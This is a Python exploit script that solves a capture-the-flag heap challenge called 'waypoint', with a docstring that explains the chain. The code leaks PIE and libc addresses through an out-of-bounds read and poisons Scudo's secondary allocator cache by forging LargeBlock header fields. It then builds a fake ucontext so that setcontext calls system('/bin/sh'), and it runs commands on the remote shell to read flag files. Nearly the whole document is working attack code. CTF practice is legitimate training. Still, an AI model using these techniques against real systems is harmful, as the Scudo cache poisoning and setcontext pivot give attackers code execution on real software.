#!/usr/bin/env python3
"""waypoint - BackdoorCTF 2026 solver.

Chain, in one connection:

  1. register 128 (NODE) and assign <name> (LINK) both end up in Scudo's primary
     size class 0xa0 (request 0x80 + 0x10 Chunk header = 0x90 -> class 0xa0).
     audit <node> -0x200 0x200 reads the 0x200 bytes before a NODE; if a LINK
     landed there, its struct leaks entry_callback (PIE), write (libc) and a
     self pointer.

  2. reserve 0x20000 returns a secondary (mmap) STORE.  The application pointer
     is Chunk header (0x10) + LargeBlock::Header (0x30) above the header, so
     calibrate <id> -0x30 0x10 writes CommitBase and CommitSize of that
     LargeBlock::Header.

  3. release frees the STORE into Scudo's MapAllocatorCache with our CommitBase
     and CommitSize.  The next large malloc retrieves the cached block, computes
     AllocPos = roundDown(CommitBase + CommitSize - Size, 16), writes a fresh
     LargeBlock::Header at AllocPos - 0x40 and returns AllocPos.
     CommitBase = PIE + 0x9810 (packet), CommitSize = 0x22820 and Size = 0x20000
     give AllocPos = PIE + 0xc030, HeaderPos = PIE + 0xbff0.  The header's
     CommitBase field at HeaderPos + 0x10 is PIE + 0xc000, which is what
     workspace_view() returns: the mark pointer becomes packet.

  4. upload 2048 fills packet with a fake ucontext.  wake calls
     setcontext(packet): rip = system, rdi = "/bin/sh", rsp = PIE + 0xc808.
"""
import argparse
import json
import re
import struct
import sys
import time

from client import Remote, parse_id

DEFAULT_HOST = "136.71.32.116"
DEFAULT_PORT = 6026

# challenge offsets
OFF_ENTRY_CALLBACK = 0x28E0
OFF_PACKET = 0x9810
OFF_WORKSPACE_VIEW = 0xC000
OFF_WS_STACK = 0xC808

# bundled libc (Ubuntu GLIBC 2.39-0ubuntu8.12)
OFF_LIBC_WRITE = 0x11C7F0
OFF_LIBC_SYSTEM = 0x58750

# scudo / cache constants used by the fake header math
RESERVE_SIZE = 0x20000
MAX_FRAG_BYTES = 8 * 0x1000        # MaxUnreleasedCachePages + MaxReleasedCachePages
CTX_LEN = 0x800                    # upload limit == packet size
CTX_STR_OFF = 0x300                # "/bin/sh" inside packet
CTX_FP_OFF = 0x1A8                 # fake fnstenv area inside packet


def p64(x):
    return struct.pack("<Q", x)


def q(buf, off, val):
    struct.pack_into("<Q", buf, off, val)


def log(msg, sink):
    line = "[%7.2fs] %s" % (time.time() - T0, msg)
    print(line, flush=True)
    sink.append(line)


def build_ucontext(pie, libc):
    ctx = bytearray(CTX_LEN)
    ctx_base = pie + OFF_PACKET
    q(ctx, 0x28, 0)                              # r8
    q(ctx, 0x30, 0)                              # r9
    q(ctx, 0x48, 0)                              # r12
    q(ctx, 0x50, 0)                              # r13
    q(ctx, 0x58, 0)                              # r14
    q(ctx, 0x60, 0)                              # r15
    q(ctx, 0x68, ctx_base + CTX_STR_OFF)         # rdi -> "/bin/sh"
    q(ctx, 0x70, 0)                              # rsi
    q(ctx, 0x78, 0)                              # rbp
    q(ctx, 0x80, 0)                              # rbx
    q(ctx, 0x88, 0)                              # rdx
    q(ctx, 0x90, 0)                              # rax
    q(ctx, 0x98, 0)                              # rcx
    q(ctx, 0xA0, pie + OFF_WS_STACK)             # rsp
    q(ctx, 0xA8, libc + OFF_LIBC_SYSTEM)         # rip = system
    q(ctx, 0xE0, ctx_base + CTX_FP_OFF)          # fpregs pointer
    struct.pack_into("<H", ctx, CTX_FP_OFF + 0x00, 0x037F)   # x87 control word
    struct.pack_into("<H", ctx, CTX_FP_OFF + 0x08, 0xFFFF)   # empty x87 tag word
    struct.pack_into("<I", ctx, 0x1C0, 0x1F80)               # mxcsr
    ctx[CTX_STR_OFF:CTX_STR_OFF + 8] = b"/bin/sh\x00"
    assert len(ctx) == CTX_LEN
    return bytes(ctx)


def attempt(host, port, sink, trace):
    r = Remote(host, port)
    trace["phases"].append({"name": "connect", "t": round(time.time() - T0, 3)})
    log("connected to %s:%d" % (host, port), sink)

    # ------------------------------------------------------------------ leak
    n_links = n_nodes = 14
    links, nodes = [], []
    for i in range(n_links):
        links.append(parse_id(r.cmd("assign LEAK%02d" % i)))
    for i in range(n_nodes):
        nodes.append(parse_id(r.cmd("register 128")))
    log("groom: %d LINK (malloc 0x80) + %d NODE (malloc 0x80) in size class 0xa0"
        % (n_links, n_nodes), sink)
    trace["phases"].append({"name": "groom", "t": round(time.time() - T0, 3)})

    pie = libc = None
    candidates = []
    for nid in nodes:
        out = r.cmd("audit %d -512 512" % nid)
        data = out[:-1] if out.endswith(b"\n") else out
        m = data.find(b"LINK!!")
        if m < 0x20 or m - 0x20 + 0x48 > len(data):
            continue
        base = m - 0x20
        selfp, cb, wr = struct.unpack_from("<QQQ", data, base + 0x28)
        name = data[base + 0x40:base + 0x60].split(b"\x00")[0].decode("latin1", "replace")
        cand = {
            "node_id": nid,
            "link_off_in_window": base,
            "link_ptr": selfp,
            "entry_callback": cb,
            "write": wr,
            "name": name,
        }
        candidates.append(cand)
        if (cb & 0xFFF) != 0x8E0 or (wr & 0xFFF) != (OFF_LIBC_WRITE & 0xFFF):
            continue
        p = cb - OFF_ENTRY_CALLBACK
        l = wr - OFF_LIBC_WRITE
        if p & 0xFFF or l & 0xFFF:
            continue
        pie, libc = p, l
        trace["leak"] = dict(cand, pie=pie, libc=libc,
                             link_hex=data[base:base + 0x80].hex())
        break
    if not pie:
        raise RuntimeError("no LINK in any audit window (%d nodes scanned)" % len(nodes))

    lk = trace["leak"]
    log("audit node 0x%x -512 512 -> LINK!! at +0x%x (link_ptr=%#x, name=%s)"
        % (lk["node_id"], lk["link_off_in_window"], lk["link_ptr"], lk["name"]), sink)
    log("  entry_callback = %#x  -> PIE  = %#x" % (lk["entry_callback"], pie), sink)
    log("  write          = %#x  -> libc = %#x" % (lk["write"], libc), sink)
    log("  system         = %#x" % (libc + OFF_LIBC_SYSTEM), sink)
    trace["phases"].append({"name": "leak", "t": round(time.time() - T0, 3)})

    # ------------------------------------------------------- fake ucontext
    ctx = build_ucontext(pie, libc)
    out = r.cmd_payload("upload %d" % len(ctx), ctx)
    if b"uploaded" not in out:
        raise RuntimeError("upload failed: %r" % out[:80])
    log("upload 2048 -> fake ucontext at %#x (rdi=%#x, rsp=%#x, rip=%#x)"
        % (pie + OFF_PACKET, pie + OFF_PACKET + CTX_STR_OFF, pie + OFF_WS_STACK,
           libc + OFF_LIBC_SYSTEM), sink)
    trace["ucontext"] = {
        "addr": pie + OFF_PACKET,
        "rdi": pie + OFF_PACKET + CTX_STR_OFF,
        "rsp": pie + OFF_WS_STACK,
        "rip": libc + OFF_LIBC_SYSTEM,
        "fpregs": pie + OFF_PACKET + CTX_FP_OFF,
        "mxcsr": 0x1F80,
        "fcw": 0x037F,
        "string": "/bin/sh",
    }
    trace["phases"].append({"name": "upload", "t": round(time.time() - T0, 3)})

    # ------------------------------------------------- cache poison + trigger
    out = r.cmd("reserve %d" % RESERVE_SIZE)
    rid = parse_id(out)
    commit_base = pie + OFF_PACKET
    commit_size = RESERVE_SIZE + 0xC030 - OFF_PACKET        # 0x22820
    alloc_pos = (commit_base + commit_size - RESERVE_SIZE) & ~0xF
    header_pos = alloc_pos - 0x40
    assert alloc_pos == pie + 0xC030 and header_pos == pie + 0xBFF0
    out = r.cmd_payload("calibrate %d -48 16" % rid, p64(commit_base) + p64(commit_size))
    if b"updated" not in out:
        raise RuntimeError("calibrate failed: %r" % out[:80])
    log("reserve 0x20000 -> id 0x%x; calibrate -0x30 0x10: CommitBase=%#x CommitSize=%#x"
        % (rid, commit_base, commit_size), sink)
    out = r.cmd("release %d" % rid)
    if b"released" not in out:
        raise RuntimeError("release failed: %r" % out[:80])
    log("release 0x%x -> cached with our CommitBase/CommitSize" % rid, sink)

    out = r.cmd("reserve %d" % RESERVE_SIZE)
    tid = parse_id(out)
    info = r.cmd("info")
    mark_set = b"mark     set" in info
    log("reserve 0x20000 -> id 0x%x: AllocPos=%#x HeaderPos=%#x; workspace_view()->mark %s"
        % (tid, alloc_pos, header_pos, "= packet" if mark_set else "NOT overwritten"), sink)
    if not mark_set:
        raise RuntimeError("cache retrieve did not land at workspace_view()")

    trace["cache"] = {
        "reserve_id": rid,
        "trigger_id": tid,
        "size": RESERVE_SIZE,
        "commit_base": commit_base,
        "commit_size": commit_size,
        "alloc_pos": alloc_pos,
        "header_pos": header_pos,
        "diff": (header_pos & ~0xFFF) - commit_base,
        "max_frag_bytes": MAX_FRAG_BYTES,
        "mark_addr": pie + OFF_WORKSPACE_VIEW,
        "mark_value": pie + OFF_PACKET,
    }
    trace["phases"].append({"name": "poison", "t": round(time.time() - T0, 3)})

    # ---------------------------------------------------------------- shell
    r.sendline("wake")
    time.sleep(0.5)
    r.s.settimeout(0.3)
    try:
        while True:
            if not r.s.recv(4096):
                break
    except Exception:
        pass
    shell_cmd = (b"echo SHELL_OK; id; cat /app/flag.txt 2>/dev/null; "
                 b"cat flag.txt 2>/dev/null; cat /flag* 2>/dev/null; echo __END__\n")
    r.s.sendall(shell_cmd)
    buf = b""
    r.s.settimeout(3)
    try:
        while b"__END__" not in buf:
            d = r.s.recv(4096)
            if not d:
                break
            buf += d
    except Exception:
        pass
    text = buf.decode("utf-8", "replace")
    m = re.search(r"flag\{[^}\r\n]+\}", text)
    flag = m.group(0) if m else None
    trace["shell_output"] = text
    trace["flag"] = flag
    trace["phases"].append({"name": "shell", "t": round(time.time() - T0, 3)})
    if not flag:
        raise RuntimeError("shell gave no flag: %r" % text[-200:])
    log("wake -> setcontext(packet) -> system(\"/bin/sh\")", sink)
    for line in text.strip().splitlines():
        if line.strip():
            log("  shell: " + line, sink)
    log("FLAG: " + flag, sink)
    r.close()
    return flag


def main():
    global T0
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=DEFAULT_HOST)
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    ap.add_argument("--attempts", type=int, default=6)
    ap.add_argument("--log", default="solve_run.log")
    ap.add_argument("--json", default="run_trace.json")
    args = ap.parse_args()

    for i in range(args.attempts):
        T0 = time.time()
        sink = []
        trace = {
            "target": "%s:%d" % (args.host, args.port),
            "attempt": i + 1,
            "phases": [],
            "groom": {"links": 14, "nodes": 14, "size_class": "0xa0"},
        }
        try:
            flag = attempt(args.host, args.port, sink, trace)
            trace["total_seconds"] = round(time.time() - T0, 2)
            log("total %.1fs" % (time.time() - T0), sink)
            with open(args.log, "w", encoding="utf-8") as f:
                f.write("\n".join(sink) + "\n")
            trace["log_lines"] = sink
            with open(args.json, "w", encoding="utf-8") as f:
                json.dump(trace, f, indent=2)
            print("FLAG:", flag)
            return 0
        except Exception as e:
            print("[!] attempt %d failed: %r" % (i + 1, e), flush=True)
            time.sleep(1.5)
    return 1


if __name__ == "__main__":
    sys.exit(main())
